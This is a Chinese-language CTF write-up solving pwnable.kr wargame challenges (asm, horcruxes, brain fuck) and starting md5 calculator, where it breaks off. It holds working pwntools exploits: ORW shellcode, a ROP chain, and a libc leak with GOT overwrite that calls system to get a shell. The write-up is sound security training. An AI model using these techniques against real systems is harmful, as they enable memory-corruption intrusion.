int main(int argc, char* argv[]){

        setvbuf(stdout, 0, _IONBF, 0);
        setvbuf(stdin, 0, _IOLBF, 0);

        printf("Welcome to shellcoding practice challenge.\n");
        printf("In this challenge, you can run your x64 shellcode under SECCOMP sandbox.\n");
        printf("Try to make shellcode that spits flag using open()/read()/write() systemcalls only.\n");
        printf("If this does not challenge you. you should play 'asg' challenge :)\n");

		// 内存映射 —— 可执行内存页，参数google吧
        char* sh = (char*)mmap(0x41414000, 0x1000, 7, MAP_ANONYMOUS | MAP_FIXED | MAP_PRIVATE, 0, 0);
        // 将上面的地址填充 NOP Sled 并复制 Stub进去
        memset(sh, 0x90, 0x1000);
        memcpy(sh, stub, strlen(stub));

		// 从标准输入读取最多 1000 字节的用户自定义 x64 shellcode，放到 stub 之后
        int offset = sizeof(stub);
        printf("give me your x64 shellcode: ");
        read(0, sh+offset, 1000);

		// 超时强制终止， Chroot 限制文件路径
        alarm(10);
        chroot("/home/asm_pwn");        // you are in chroot jail. so you can't use symlink in /tmp
        // 加载沙箱
        sandbox();
        // 将 sh 指针转换为函数指针并调用
        ((void (*)(void))sh)();
        return 0;
}
```

flag名很长，沙箱没什么好说的，就是给我们限制一个安全环境。然后读取我们输入的shellcode，然后执行。限时十秒
这里脚本写好open flag，再write到标准输出就可以了。

那个stub变量可以用pwntools的disasm函数，从机器码反编译成汇编：

```
>>> from pwn import *
>>> print(disasm(b'\x48\x31\xc0\x48\x31\xdb\x48\x31\xc9\x48\x31\xd2\x48\x31\xf6\x48\x31\xff\x48\x31\xed\x4d\x31\xc0\x4d\x31\xc9\x4d\x31\xd2\x4d\x31\xdb\x4d\x31\xe4\x4d\x31\xed\x4d\x31\xf6\x4d\x31\xff'))
   0:   48                      dec    eax
   1:   31 c0                   xor    eax, eax
   3:   48                      dec    eax
   4:   31 db                   xor    ebx, ebx
   6:   48                      dec    eax
   7:   31 c9                   xor    ecx, ecx
   9:   48                      dec    eax
   a:   31 d2                   xor    edx, edx
   c:   48                      dec    eax
   d:   31 f6                   xor    esi, esi
   f:   48                      dec    eax
  10:   31 ff                   xor    edi, edi
  12:   48                      dec    eax
  13:   31 ed                   xor    ebp, ebp
  15:   4d                      dec    ebp
  16:   31 c0                   xor    eax, eax
  18:   4d                      dec    ebp
  19:   31 c9                   xor    ecx, ecx
  1b:   4d                      dec    ebp
  1c:   31 d2                   xor    edx, edx
  1e:   4d                      dec    ebp
  1f:   31 db                   xor    ebx, ebx
  21:   4d                      dec    ebp
  22:   31 e4                   xor    esp, esp
  24:   4d                      dec    ebp
  25:   31 ed                   xor    ebp, ebp
  27:   4d                      dec    ebp
  28:   31 f6                   xor    esi, esi
  2a:   4d                      dec    ebp
  2b:   31 ff                   xor    edi, edi
```

很明显是清空寄存器，可能是怕寄存器初始内容影响payload
至于shellcode可以用pwntools自带的组件生成，张剑威老师讲过这个，具体调用系统命令跟之前的`ret2syscall`差不多，就是找各种gadget，往寄存器写参数，最后压入系统调用号就行。我不太建议写汇编，因为学汇编不快乐。

操作系统是分层执行命令的，读取一个文件，需要open把文件打开，返回一个句柄。read就是从句柄那里拿到内容，write是把内容向0/1/2输出。

64位系统，函数的返回值都会放在`rax`寄存器，我们就从此读取length长度内容，存到rsp寄存器，再从rsp写到标准输出就行

```python
from pwn import *

context(arch="amd64", os="linux")
flag = "this_is_pwnable.kr_flag_file_please_read_this_file.sorry_the_file_name_is_very_loooooooooooooooooooooooooooooooooooooooooooooooooooooooooooooooooooooooooooo0000000000000000000000000ooooooooooooooooooooooo000000000000o0o0o0o0o0o0ong"

asm_code = (
    shellcraft.open(flag)
    + shellcraft.read("rax", "rsp", 100)
    + shellcraft.write(1, "rsp", 100)
)
shellcode = asm(asm_code)

io = remote("localhost", 9026)
io.recv()
io.sendline(shellcode)
print(io.recvall().decode())
```

flag：`Mak1ng_5helLcodE_i5_veRy_eaSy`

### horcruxes

> Voldemort concealed his splitted soul inside 7 horcruxes.
> Find all horcruxes, and ROP it!
> author: jiwon choi
>
> ssh [horcruxes@pwnable.kr](mailto:horcruxes@pwnable.kr)
> -p2222 (pw:guest)

喔，要rop了，入门篇的最后一个居然是rop

```
[*] '/home/horcruxes/horcruxes'
    Arch:       i386-32-little
    RELRO:      Full RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        No PIE (0x8040000)
    Stripped:   No
```

看起来没什么保护

```c
int __cdecl main(int argc, const char **argv, const char **envp)
{
  int v4; // [esp+0h] [ebp-Ch]

  setvbuf(stdout, nullptr, 2, 0);
  setvbuf(stdin, nullptr, 2, 0);
  alarm(0x3Cu); // 60u，限时1分钟
  hint(); // 这个提示说摧毁七个伏地魔的神器
  init_ABCDEFG(); //七个变量生成随机字符串，存入变量sum
  v4 = seccomp_init(0); // 默认拒绝所有系统调用
  // 加白名单，2147418112是0x7FFF0000，代表SCMP_ACT_ALLOW（允许该系统调用）
  seccomp_rule_add(v4, 2147418112, 173, 0); // rt_sigreturn
  seccomp_rule_add(v4, 2147418112, 5, 0); // open
  seccomp_rule_add(v4, 2147418112, 295, 0); // mmap2
  seccomp_rule_add(v4, 2147418112, 3, 0); // read
  seccomp_rule_add(v4, 2147418112, 4, 0); // write
  seccomp_rule_add(v4, 2147418112, 252, 0); // exit_group
  seccomp_load(v4);
  return ropme();
}
```

```c
int init_ABCDEFG()
{
  int result; // eax
  unsigned int buf; // [esp+8h] [ebp-10h] BYREF
  int fd; // [esp+Ch] [ebp-Ch]
  // 读取种子，生成真随机数
  fd = open("/dev/urandom", 0);
  if ( read(fd, &buf, 4u) != 4 )
  {
    puts("/dev/urandom error");
    exit(0);
  }
  close(fd);
  srand(buf);
  // -559038737是0xDEADBEEF。有符号值的溢出后的值
  a = -559038737 * rand() % 0xCAFEBABE;
  b = -559038737 * rand() % 0xCAFEBABE;
  c = -559038737 * rand() % 0xCAFEBABE;
  d = -559038737 * rand() % 0xCAFEBABE;
  e = -559038737 * rand() % 0xCAFEBABE;
  f = -559038737 * rand() % 0xCAFEBABE;
  g = -559038737 * rand() % 0xCAFEBABE;
  // 计算 7 个变量的和，存入全局变量 sum
  result = f + e + d + c + b + a + g;
  sum = result;
  return result;
}
```

```c
int ropme()
{
  char s[100]; // [esp+4h] [ebp-74h] BYREF
  int v2; // [esp+68h] [ebp-10h] BYREF
  int fd; // [esp+6Ch] [ebp-Ch]

  // 选单
  printf("Select Menu:");
  __isoc99_scanf("%d", &v2);
  getchar();
  // 输入的值等于哪个变量就跳转某个函数，函数都是输出不同的话
  if ( v2 == a )
  {
    A();
  }
  else if ( v2 == b )
  {
    B();
  }
  else if ( v2 == c )
  {
    C();
  }
  else if ( v2 == d )
  {
    D();
  }
  else if ( v2 == e )
  {
    E();
  }
  else if ( v2 == f )
  {
    F();
  }
  else if ( v2 == g )
  {
    G();
  }
  else
  {
	// 都没猜中
    printf("How many EXP did you earned? : ");
    gets(s);
    // 输入的值转成整数后等于sum
    if ( atoi(s) == sum )
    {
	  // 一套读取flag的操作
      fd = open("/home/horcruxes_pwn/flag", 0);
      s[read(fd, s, 0x64u)] = 0;
      puts(s);
      close(fd);
      exit(0);
    }
    puts("You'd better get more experience to kill Voldemort");
  }
  return 0;
}
```

使用gest获取值，存在栈溢出，而且可以读取全局变量吧。
很明显200个垃圾数据，就触发了段错误：

```console
horcruxes@ubuntu:~$ ./horcruxes
Voldemort concealed his splitted soul inside 7 horcruxes.
Find all horcruxes, and destroy it!

Select Menu:1
How many EXP did you earned? : aaaabaaacaaadaaaeaaafaaagaaahaaaiaaajaaakaaalaaamaaanaaaoaaapaaaqaaaraaasaaataaauaaavaaawaaaxaaayaaaaaaabaaacaaadaaaeaaafaaagaaahaaaiaaajaaakaaalaaamaaanaaaoaaapaaaqaaaraaasaaataaauaaavaaawaaaxaaayaaa
You'd better get more experience to kill Voldemort
Segmentation fault (core dumped)
```

函数给了ORW代码，所以我写rop链就好了，栈：

```console
pwndbg> stack 40
00:0000│ esp 0xffffda90 —▸ 0xffffdaa4 ◂— 'KKKK'
01:0004│-084 0xffffda94 —▸ 0xf7ffcb80 (_rtld_global_ro) ◂— 0
02:0008│-080 0xffffda98 —▸ 0xffffdb18 —▸ 0xffffdb38 —▸ 0xf7ffd020 (_rtld_global) —▸ 0xf7ffda40 ◂— ...
03:000c│-07c 0xffffda9c —▸ 0x804154a (ropme+63) ◂— mov edx, dword ptr [ebp - 0x10]
04:0010│-078 0xffffdaa0 —▸ 0x8046280 ◂— 0x8046
05:0014│ eax 0xffffdaa4 ◂— 'KKKK'
06:0018│-070 0xffffdaa8 ◂— 0
07:001c│-06c 0xffffdaac —▸ 0x8046280 ◂— 0x8046
08:0020│-068 0xffffdab0 ◂— 0x3c /* '<' */
09:0024│-064 0xffffdab4 ◂— 1
0a:0028│-060 0xffffdab8 ◂— 0
0b:002c│-05c 0xffffdabc ◂— 0x10451a0
0c:0030│-058 0xffffdac0 —▸ 0xf7f92adb ◂— add ebx, 0x1e525
0d:0034│-054 0xffffdac4 —▸ 0xf7f9339c ◂— add ebx, 0x1dc64
0e:0038│-050 0xffffdac8 —▸ 0x8046280 ◂— 0x8046
0f:003c│-04c 0xffffdacc ◂— 0x3b7f9b00
10:0040│-048 0xffffdad0 ◂— 0
11:0044│-044 0xffffdad4 —▸ 0xf7ffcb80 (_rtld_global_ro) ◂— 0
12:0048│-040 0xffffdad8 —▸ 0xf7f92e6d ◂— add ebx, 0x1e193
13:004c│-03c 0xffffdadc —▸ 0xf7fb1000 ◂— 0x20ef0
14:0050│-038 0xffffdae0 —▸ 0x80451a0 ◂— 0xa1b2c3d4
15:0054│-034 0xffffdae4 —▸ 0xf7ffcb80 (_rtld_global_ro) ◂— 0
16:0058│-030 0xffffdae8 —▸ 0xffffdb38 —▸ 0xf7ffd020 (_rtld_global) —▸ 0xf7ffda40 ◂— 0
17:005c│-02c 0xffffdaec —▸ 0xf7f91c54 (seccomp_load+84) ◂— add esp, 0x10
18:0060│-028 0xffffdaf0 —▸ 0x80451a0 ◂— 0xa1b2c3d4
19:0064│-024 0xffffdaf4 ◂— 0
1a:0068│-020 0xffffdaf8 —▸ 0xf7fb1000 ◂— 0x20ef0
1b:006c│-01c 0xffffdafc —▸ 0x8043f90 (_GLOBAL_OFFSET_TABLE_) —▸ 0x8043e90 (_DYNAMIC) ◂— 1
1c:0070│-018 0xffffdb00 —▸ 0xf7f91c0b (seccomp_load+11) ◂— add ebx, 0x1f3f5
1d:0074│-014 0xffffdb04 —▸ 0x8043f90 (_GLOBAL_OFFSET_TABLE_) —▸ 0x8043e90 (_DYNAMIC) ◂— 1
1e:0078│-010 0xffffdb08 ◂— 1
1f:007c│-00c 0xffffdb0c —▸ 0x80414f9 (main+254) ◂— add esp, 0x10
20:0080│-008 0xffffdb10 —▸ 0x80451a0 ◂— 0xa1b2c3d4
21:0084│-004 0xffffdb14 —▸ 0x8043f90 (_GLOBAL_OFFSET_TABLE_) —▸ 0x8043e90 (_DYNAMIC) ◂— 1
22:0088│ ebp 0xffffdb18 —▸ 0xffffdb38 —▸ 0xf7ffd020 (_rtld_global) —▸ 0xf7ffda40 ◂— 0
23:008c│+004 0xffffdb1c —▸ 0x8041501 (main+262) ◂— lea esp, [ebp - 8]
24:0090│+008 0xffffdb20 —▸ 0xffffdb60 —▸ 0xf7f85000 (_GLOBAL_OFFSET_TABLE_) ◂— 0x229dac
25:0094│+00c 0xffffdb24 —▸ 0xf7fbe95c —▸ 0xf7ffdba0 —▸ 0xf7fbea94 —▸ 0xf7ffda40 ◂— ...
26:0098│+010 0xffffdb28 —▸ 0xf7fbeec0 —▸ 0xf7d75cc6 ◂— 'GLIBC_PRIVATE'
27:009c│+014 0xffffdb2c —▸ 0x80451a0 ◂— 0xa1b2c3d4
```

ORW的汇编：

```console
.text:08041625 ; 44:       fd = open("/home/horcruxes_pwn/flag", 0);
.text:08041625                 sub     esp, 8
.text:08041628                 push    0               ; oflag
.text:0804162A                 lea     eax, (aHomeHorcruxesP - 8043F90h)[ebx] ; "/home/horcruxes_pwn/flag"
.text:08041630                 push    eax             ; file
.text:08041631                 call    _open
.text:08041636                 add     esp, 10h
.text:08041639                 mov     [ebp+fd], eax
.text:0804163C ; 45:       s[read(fd, s, 0x64u)] = 0;
.text:0804163C                 sub     esp, 4
.text:0804163F                 push    64h ; 'd'       ; nbytes
.text:08041641                 lea     eax, [ebp+s]
.text:08041644                 push    eax             ; buf
.text:08041645                 push    [ebp+fd]        ; fd
.text:08041648                 call    _read
.text:0804164D                 add     esp, 10h
.text:08041650                 mov     [ebp+eax+s], 0
.text:08041655 ; 46:       puts(s);
.text:08041655                 sub     esp, 0Ch
.text:08041658                 lea     eax, [ebp+s]
.text:0804165B                 push    eax             ; s
.text:0804165C                 call    _puts
.text:08041661 ; 47:       close(fd);
.text:08041661                 add     esp, 10h
.text:08041664                 sub     esp, 0Ch
.text:08041667                 push    [ebp+fd]        ; fd
.text:0804166A                 call    _close
.text:0804166F ; 48:       exit(0);
.text:0804166F                 add     esp, 10h
.text:08041672                 sub     esp, 0Ch
.text:08041675                 push    0               ; status
.text:08041677                 call    _exit
```

可以看到是连续的，那我跳到open就可以了，但是一直不行：

```console
horcruxes@ubuntu:~$ cat /tmp/ho/exp.py
from pwn import *

context.log_level= 'debug'
orw = 0x08041625
payload = b'K' * 120 + p32(orw)
io = process('./horcruxes')
io.sendlineafter(b'Select Menu:',str(1).encode())
io.sendlineafter(b'? :',payload)
# print(io.recv().decode())
io.interactive()
horcruxes@ubuntu:~$ python /tmp/ho/exp.py
[+] Starting local process './horcruxes' argv=[b'./horcruxes'] : pid 584685
[DEBUG] Received 0x6b bytes:
    b'Voldemort concealed his splitted soul inside 7 horcruxes.\n'
    b'Find all horcruxes, and destroy it!\n'
    b'\n'
    b'Select Menu:'
[DEBUG] Sent 0x2 bytes:
    b'1\n'
[DEBUG] Received 0x1f bytes:
    b'How many EXP did you earned? : '
[DEBUG] Sent 0x7d bytes:
    00000000  4b 4b 4b 4b  4b 4b 4b 4b  4b 4b 4b 4b  4b 4b 4b 4b  │KKKK│KKKK│KKKK│KKKK│
    *
    00000070  4b 4b 4b 4b  4b 4b 4b 4b  25 16 04 08  0a           │KKKK│KKKK│%···│·│
    0000007d
[*] Switching to interactive mode
 [DEBUG] Received 0x33 bytes:
    b"You'd better get more experience to kill Voldemort\n"
You'd better get more experience to kill Voldemort
[*] Got EOF while reading in interactive
```

而跳转abcd函数却可以：

```console
horcruxes@ubuntu:~$ cat /tmp/ho/exp.py
from pwn import *

context.log_level= 'debug'
orw = 0x0804129D
payload = b'K' * 120 + p32(orw)
io = process('./horcruxes')
io.sendlineafter(b'Select Menu:',str(1).encode())
io.sendlineafter(b'? :',payload)
# print(io.recv().decode())
io.interactive()
horcruxes@ubuntu:~$ python /tmp/ho/exp.py
[+] Starting local process './horcruxes' argv=[b'./horcruxes'] : pid 586202
[DEBUG] Received 0x5e bytes:
    b'Voldemort concealed his splitted soul inside 7 horcruxes.\n'
    b'Find all horcruxes, and destroy it!\n'
[DEBUG] Received 0x1 bytes:
    b'\n'
[DEBUG] Received 0xc bytes:
    b'Select Menu:'
[DEBUG] Sent 0x2 bytes:
    b'1\n'
[DEBUG] Received 0x1f bytes:
    b'How many EXP did you earned? : '
[DEBUG] Sent 0x7d bytes:
    00000000  4b 4b 4b 4b  4b 4b 4b 4b  4b 4b 4b 4b  4b 4b 4b 4b  │KKKK│KKKK│KKKK│KKKK│
    *
    00000070  4b 4b 4b 4b  4b 4b 4b 4b  9d 12 04 08  0a           │KKKK│KKKK│····│·│
    0000007d
[*] Switching to interactive mode
 [DEBUG] Received 0x63 bytes:
    b"You'd better get more experience to kill Voldemort\n"
    b'You found "Tom Riddle\'s Diary" (EXP +486248299)\n'
You'd better get more experience to kill Voldemort
You found "Tom Riddle's Diary" (EXP +486248299)
[*] Got EOF while reading in interactive
```

本地调试是可以打印sum值的，但是flag在远程服务器内存里面。不能直接打印sum输入，如果通过构造print sum可能可以，不过太麻烦了。
所以思路是，连续跳转7个函数获得他们的七个变量值，然后跳转到ropme函数，输入此值。
调试完如下：

```console
[DEBUG] Sent 0x95 bytes:
    00000000  4b 4b 4b 4b  4b 4b 4b 4b  4b 4b 4b 4b  4b 4b 4b 4b  │KKKK│KKKK│KKKK│KKKK│
    *
    00000070  4b 4b 4b 4b  4b 4b 4b 4b  9d 12 04 08  cf 12 04 08  │KKKK│KKKK│····│····│
    00000080  01 13 04 08  33 13 04 08  65 13 04 08  97 13 04 08  │····│3···│e···│····│
    00000090  c9 13 04 08  0a                                     │····│·│
    00000095
[+] Receiving all data: Done (400B)
[DEBUG] Received 0x18f bytes:
    b"You'd better get more experience to kill Voldemort\n"
    b'You found "Tom Riddle\'s Diary" (EXP +562380540)\n'
    b'You found "Marvolo Gaunt\'s Ring" (EXP +611155077)\n'
    b'You found "Helga Hufflepuff\'s Cup" (EXP +-1487860692)\n'
    b'You found "Salazar Slytherin\'s Locket" (EXP +25295173)\n'
    b'You found "Rowena Ravenclaw\'s Diadem" (EXP +478526694)\n'
    b'You found "Nagini the Snake" (EXP +72754451)\n'
    b'You found "Harry Potter" (EXP +43094901)\n'
[*] Process '/home/horcruxes/horcruxes' stopped with exit code -11 (SIGSEGV) (pid 743638)
```

循环获取地址，再跳到ropme输入

```python
from pwn import *
# context.log_level = 'DEBUG'
A = 0x0804129D
B = 0x080412CF
C = 0x08041301
D = 0x08041333
E = 0x08041365
F = 0x08041397
G = 0x080413C9
ropme = 0x0804150B

payload = b'K' * 120 + p32(A) + p32(B) + p32(C) + p32(D) + p32(E) + p32(F) + p32(G) + p32(ropme)
io = remote('localhost',9032)
io.sendlineafter(b'Select Menu:', str(1).encode())
io.sendlineafter(b'? :', payload)
arr = [0] * 7
for i in range(7):
    io.recvuntil(b'EXP +',drop = True)
    arr[i] = int(io.recvuntil(b')',drop = True))
    print(arr[i])

res = sum(arr)
print('result:',res)
io.sendlineafter(b'Select Menu:', str(1).encode())
io.sendlineafter(b'? :', str(res).encode())
print(io.recvall())
```

这个脚本居然是好是坏，然后才知道 res 有时候会发生32位的整数溢出，超过`2^32 -1` 后输入程序后被溢出处理了：
C 语言直接相加得到的溢出，采用一种 **补码模 232 回绕** 的方式计算和，我们后面的脚本也会用这种方式处理

```console
horcruxes@ubuntu:/tmp/ho$ python exp.py
[+] Opening connection to localhost on port 9032: Done
-1945348568
975697595
1106329182
1898166304
-944707200
331707676
-1572631988
result: -150786999
[+] Receiving all data: Done (35B)
[*] Closed connection to localhost port 9032
b' The_M4gic_sp3l1_is_Avada_Ked4vra\n\n'
horcruxes@ubuntu:/tmp/ho$ python exp.py
[+] Opening connection to localhost on port 9032: Done
1099854830
-1615582172
763123778
637798602
293614253
535174699
844835418
result: 2558819408
[+] Receiving all data: Done (52B)
[*] Closed connection to localhost port 9032
b" You'd better get more experience to kill Voldemort\n"
```

处理了一下溢出，并且使用远程连接，这样随意在虚拟机就能运行：

```python
from pwn import *

A = 0x0804129D
B = 0x080412CF
C = 0x08041301
D = 0x08041333
E = 0x08041365
F = 0x08041397
G = 0x080413C9
ropme = 0x0804150B

payload = b'K' * 120 + p32(A) + p32(B) + p32(C) + p32(D) + p32(E) + p32(F) + p32(G) + p32(ropme)
sh = ssh('horcruxes', 'pwnable.kr', password='guest', port=2222)
io = sh.remote('0',9032)
io.sendlineafter(b'Select Menu:', str(1).encode())
io.sendlineafter(b'? :', payload)
arr = [0] * 7
for i in range(7):
    io.recvuntil(b'EXP +',drop = True)
    arr[i] = int(io.recvuntil(b')',drop = True))

res = sum(arr)
# 处理溢出
res = (res + 2**31) % 2**32 - 2**31
io.sendlineafter(b'Select Menu:', str(1).encode())
io.sendlineafter(b'? :', str(res).encode())
print(io.recvall())
io.close()
sh.close()
```

## Rookiss

### brain fuck

> I made a simple brain-fuck language emulation program written in C.
> The [ ] commands are not implemented yet. However the rest functionality seems working fine.
> Find a bug and exploit it to get a shell.
>
> ssh [brainfuck@pwnable.kr](mailto:brainfuck@pwnable.kr)
> -p2222 (pw: guest)

前一章总共90分，这题就100了，务必拿下！

```console
brainfuck@ubuntu:~$ checksec brainfuck
[*] '/home/brainfuck/brainfuck'
    Arch:       i386-32-little
    RELRO:      Partial RELRO
    Stack:      Canary found
    NX:         NX enabled
    PIE:        No PIE (0x8048000)
    Stripped:   No
```

```c
int __cdecl main(int argc, const char **argv, const char **envp)
{
  size_t i; // [esp+28h] [ebp-40Ch]
  char s[1024]; // [esp+2Ch] [ebp-408h] BYREF
  unsigned int v6; // [esp+42Ch] [ebp-8h]

  v6 = __readgsdword(0x14u);
  setvbuf(stdout, nullptr, 2, 0);
  setvbuf(stdin, nullptr, 1, 0);
  p = (int)&tape; // tape地址转整型赋给p
  puts("welcome to brainfuck testing system!!");
  puts("type some brainfuck instructions except [ ]");
  memset(s, 0, sizeof(s));
  fgets(s, 1024, stdin);
  for ( i = 0; i < strlen(s); ++i )
    do_brainfuck(s[i]);
  return 0;
}
```

```c
int __cdecl do_brainfuck(char a1)
{
  int result; // eax
  _BYTE *v2; // ebx

  result = a1 - 43; // 没用的赋值
  switch ( a1 )
  {
    case '+':
      result = p;
      //由于p之前是整型，这里强制转换成字节指针，_BYTE *代表字节类型的指针
      ++*(_BYTE *)p; //这里解引用了，所以是指向的值自增
      break;
    case ',':
      v2 = (_BYTE *)p;
      // 从标准输入缓冲区读取「下一个待读取」的字符，并返回它的 ASCII 码（int 类型）
      result = getchar();
      *v2 = result;
      break;
    case '-':
      result = p;
      --*(_BYTE *)p;
      break;
    case '.':
      result = putchar(*(char *)p);
      break;
    case '<':
      result = --p;
      break;
    case '>':
      result = ++p;
      break;
    case '[':
      result = puts("[ and ] not supported.");
      break;
    default:
      return result;
  }
  return result;
}
```

打过CTF的肯定都知道brainfuck，这里不多说了

main没什么特别，就是把tape的指针转成整型。然后进入一个简单的brain fuck模拟程序

这个程序遍历输入的字符，然后根据字符内容做一些操作

| 字符 | 操作 |
| --- | --- |
| + | p指向的值自增1，就是tape+1 |
| , | 读取下一个字符，赋给p指向的值，改写tape |
| - | p指向的值自减1，就是tape-1 |
| . | 打印p指向的值，打印tape |
| < | p自减，指p的值，也就是保存的tape地址 |
| > | p自增，指p的值，也就是保存的tape地址 |
| [ | 不支持 |

漏洞在于do_brainfuck没有什么限制，通过`<`和`>`可以把指针指向正负1024的区域。用`.`打印p的值，计算偏移。然后来来回回调用输入。

这里的利用点是

```c
  memset(s, 0, sizeof(s));
  fgets(s, 1024, stdin);
```

把 memset改成gets，fgets改成system，因为他们都有s参数，这样可以把参数写成`/bin/sh`，达到命令执行

问题在于如何获取fgets和system，他们都在libc里面，所以需要泄露libc，而brainfuck模拟器函数，可以做到这一点，我们先移动指针，然后打印指针就行了。

这里没有开PIE，所以本地地址与远程一样。

```console
pwndbg> p &p
$1 = (<data variable, no debug info> *) 0x804a080 <p>
pwndbg> p &tape
$2 = (<data variable, no debug info> *) 0x804a0a0 <tape>
pwndbg> x/x &p
0x804a080 <p>:  0x0804a0a0
pwndbg> x/x &tape
0x804a0a0 <tape>:       0x00000000
```

可以看到，p里存储的是tape的地址，在我输入`<`，进行一次有效switch后，保存的值果然减少了1：

```console
pwndbg> x/x &p
0x804a080 <p>:  0x0804a09f
```

我输入`,`，然后输入`KKKK`，getchar只取一个值，并且赋给了起始位置：

```console
pwndbg> x/x &tape
0x804a0a0 <tape>:       0x0000004b
```

所以写入地址的话，要每次移动一个字节再写入。小端序是低地址在低位，所以写地址应该`,>`4次。泄露地址要`.>`4次，接收它无需做一次逆序拼接。用pwntools的`u32`解包就自动把小端序字节流解码成正常地址。

**注意，逐个读写字节后，指针指向末尾，应该再`<`4次，让指针指向开头，也就是还原指针的位置，后续做其他got表项的计算更方便点。**

> 我在调试的时候用的`recv(4)`接收地址，但是有时候成功有时候失败，因为recv是最多读 4 字节，只要当前缓冲区里有数据就先返回，而Linux pipe / stdio 调度导致：有时候4字节一起到达，有时候只到1字节，有时候2+2，有时候3+1。所以这里改用`recvn(4)`，它表示一定等到 4 字节再返回。
>
> 如何写？由于getchar只从缓冲区取一个字节，所以我们一次发四个字节，它写一次，移动一下，再读写一次。
> {: .prompt-tip }

思路：泄漏putchar真实地址，计算偏移。根据偏移计算system和gets真实地址。改写putchar表项值为main，修改memset为gets,修改fgets为system。最后再用`.`触发putchar即可，从而调用main，调用里面的system。

小插曲，我脚本是在靶机上面vim写的。我逻辑检查了许多遍，完全没有问题，但靶机本地就是拿不到shell，我改成`remote('localhost', 9001)`居然拿到了shell。然后恍然大悟，靶机用的libc是`/lib/i386-linux-gnu/libc.so.6`，即使服务也在靶机上的，但是那个服务用的是题目给的`/home/brainfuck/libc-2.23.so`。所以在获取libc里的函数地址时就对不上了。

所以打本地就用ldd看一下，再加载本地的。打远程再切换到系统给的。

直接出flag的exp：

```python
from pwn import *
# context.log_level = 'debug'

libc = ELF('/home/brainfuck/libc-2.23.so') # remote
# libc = ELF('/lib/i386-linux-gnu/libc.so.6') # local
elf = ELF('/home/brainfuck/brainfuck')

main_ad = elf.symbols['main']
tape_ad = elf.symbols['tape']
putchar_got = elf.got['putchar']
memset_got = elf.got['memset']
fgets_got = elf.got['fgets']

move = tape_ad - putchar_got
payload = b'.' + b'<' * move # trigger putchar & move to putchar
payload += b'.>' * 4 + b'<' * 4 # print putchar address
payload += b',>' * 4 + b'<' * 4 # write main address
payload += b'<' * (putchar_got - memset_got) # move to memset
payload += b',>' * 4 + b'<' * 4 # write gets address
payload += b'<' * (memset_got - fgets_got) # move to fgets
payload += b',>' * 4 + b'<' * 4 # write system
payload += b'.' # ret to main

# io = process('/home/brainfuck/brainfuck')
io = remote('localhost',9001)
io.recvuntil(b' [ ]\n')
io.sendline(payload)
io.recv(1) # recv bytes of first .
putchar_ad = io.recvn(4)
putchar_ad = u32(putchar_ad)

offset = putchar_ad - libc.symbols['putchar']
gets_ad = libc.symbols['gets'] + offset
system_ad = libc.symbols['system'] + offset

io.send(p32(main_ad))
io.send(p32(gets_ad))
io.send(p32(system_ad))
io.recvuntil(b'[ ]\n')
io.sendline(b'cat b*/f*')
print(io.recv())
# io.interactive()
```

学到很多

### md5 calculator

> I made a simple MD5 calculator as a network service.
> I made sure the service is protected with stack canary option.
> So no need to worry about BoF.
>
> ssh [md5calculator@pwnable.kr](mailto:md5calculator@pwnable.kr)
> -p2222 (pw:guest)

```console
md5calculator@ubuntu:~$ checksec md5calculator
[*] '/home/md5calculator/md5calculator'
    Arch:       i386-32-little
    RELRO:      Partial RELRO
    Stack:      Canary found
    NX:         NX enabled
    PIE:        No PIE (0x8048000)
    Stripped:   No
```

本地启动提示缺少库，远程测试一下：

```console
md5calculator@ubuntu:~$ nc 0 9002
- Welcome to the free MD5 calculating service -
Are you human? input captcha : -1361061557
-1361061557
Welcome! you are authenticated.
Encode your data with BASE64 then paste me!
AAA
MD5(data) : 693e9af84d3dfcc71e640e005bdc5e2e
Thank you for using our service.
sh: 1: cannot create log: Read-only file system
A
B
C
md5calculator@ubuntu:~$ nc 0 9002
- Welcome to the free MD5 calculating service -
Are you human? input captcha : -368125156
-368125156
Welcome! you are authenticated.
Encode your data with BASE64 then paste me!
ABC
MD5(data) : 693e9af84d3dfcc71e640e005bdc5e2e
Thank you for using our service.
sh: 1: cannot create log: Read-only file system
adad
ls
whoami
```

发现，输入AAA和ABC的哈希是一样的，不知道是什么处理的，然后输入三次就退出。哈希解密显示如下：

![](./images/01.webp)

IDA:

```c
int __cdecl main(int argc, const char **argv, const char **envp)
{
  time_t v3; // eax
  int v5; // [esp+18h] [ebp-8h] BYREF
  int v6; // [esp+1Ch] [ebp-4h]

  setvbuf(stdout, nullptr, 1, 0);
  setvbuf(stdin, nullptr, 1, 0);
  puts("- Welcome to the free MD5 calculating service -");
    // v3是当前时间戳
  v3 = time(nullptr);
    // 设置种子
  srand(v3);
    // 生成验证码赋给v6
  v6 = my_hash();
  printf("Are you human? input captcha : %d\n", v6);
  __isoc99_scanf("%d", &v5);
    // 比对输入值与v6
  if ( v6 != v5 )
  {
    puts("wrong captcha!");
    exit(0);
  }
  puts("Welcome! you are authenticated.");
  puts("Encode your data with BASE64 then paste me!");
    // 进入哈希函数
  process_hash();
  puts("Thank you for using our service.");
    // 把当前时间写到日志里
  system("echo `date` >> log");
  return 0;
}
```

```c
int my_hash()
{
  int i; // [esp+0h] [ebp-38h]
  _BYTE v2[4]; // [esp+Ch] [ebp-2Ch]
  int v3; // [esp+10h] [ebp-28h]
  int v4; // [esp+14h] [ebp-24h]
  int v5; // [esp+18h] [ebp-20h]
  int v6; // [esp+1Ch] [ebp-1Ch]
  int v7; // [esp+20h] [ebp-18h]
  int v8; // [esp+24h] [ebp-14h]
  int v9; // [esp+28h] [ebp-10h]
  unsigned int v10; // [esp+2Ch] [ebp-Ch]
	// Canary保护措施
  v10 = __readgsdword(0x14u);
  for ( i = 0; i <= 7; ++i )
      // 以 v2 的地址为起点，每次偏移 4 * i 字节，并写入一个 DWORD（4 字节整数）
    *(_DWORD *)&v2[4 * i] = rand();
    // v2到v9都是连续的，所以每个都赋值了。
    // 这里的运算包含了v10，也就是Canary的值
  return v6 - v8 + v9 + v10 + v4 - v5 + v3 + v7;
}
```

```c
unsigned int process_hash()
{
  int v1; // [esp+14h] [ebp-214h]
  char *ptr; // [esp+18h] [ebp-210h]
  _BYTE v3[512]; // [esp+1Ch] [ebp-20Ch] BYREF
  unsigned int v4; // [esp+21Ch] [ebp-Ch]

    // Canary
  v4 = __readgsdword(0x14u);
  memset(v3, 0, sizeof(v3));
    // 清空输入缓冲区的残余字符，直到遇到换行符（ASCII 10）
  while ( getchar() != 10 )
    ;
  memset(g_buf, 0, sizeof(g_buf));
